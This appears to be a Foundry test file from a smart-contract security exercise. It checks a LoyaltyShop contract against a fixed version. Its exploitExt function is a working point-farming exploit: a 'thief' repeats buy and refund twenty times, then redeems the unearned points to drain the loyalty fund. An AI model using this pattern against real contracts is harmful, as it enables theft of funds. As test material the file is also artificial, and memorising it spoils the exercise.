// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;
import {LoyaltyShop} from "../src/LoyaltyShop.sol";
import {LoyaltyShopFixed} from "../src/LoyaltyShopFixed.sol";
interface Vm { function prank(address) external; function prank(address, address) external; function deal(address, uint256) external; function warp(uint256) external; function load(address, bytes32) external view returns (bytes32); }
Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
interface IL { function buy() external payable; function refund() external; function redeem(uint256) external; function withdrawSales() external; function points(address) external view returns (uint256); }
contract Level_T3_03_Test {
    address thief = address(0xBAD);
    receive() external payable {}
    function _deploy(bool f) internal returns (IL s) { s = f ? IL(address(new LoyaltyShopFixed{value: 1 ether}())) : IL(address(new LoyaltyShop{value: 1 ether}())); }
    function exploitExt(IL s) external { vm.deal(thief, 1 ether); for (uint256 i; i < 20; i++) { vm.prank(thief); s.buy{value: 1 ether}(); vm.prank(thief); s.refund(); } vm.prank(thief); s.redeem(1 ether); }
    function test_exploitWorksOnVulnerable() public { IL s = _deploy(false); this.exploitExt(s); require(thief.balance == 2 ether && address(s).balance == 0, "farmed the whole loyalty fund"); }
    function test_exploitFailsOnFixed() public { IL s = _deploy(true); bool ok; try this.exploitExt(s) { ok = true; } catch {} require(!ok && address(s).balance == 1 ether, "points go back with the refund"); }
    function _normal(IL s) internal { address u = address(0xB0B); vm.deal(u, 2 ether); vm.prank(u); s.buy{value: 1 ether}(); vm.prank(u); s.buy{value: 1 ether}(); vm.prank(u); s.refund(); vm.prank(u); s.redeem(0.05 ether); require(u.balance == 1.05 ether, "kept points for the kept purchase"); uint256 b = address(this).balance; s.withdrawSales(); require(address(this).balance == b + 1 ether, "owner paid"); }
    function test_normalUseVulnerable() public { _normal(_deploy(false)); }
    function test_normalUseFixed() public { _normal(_deploy(true)); }
}
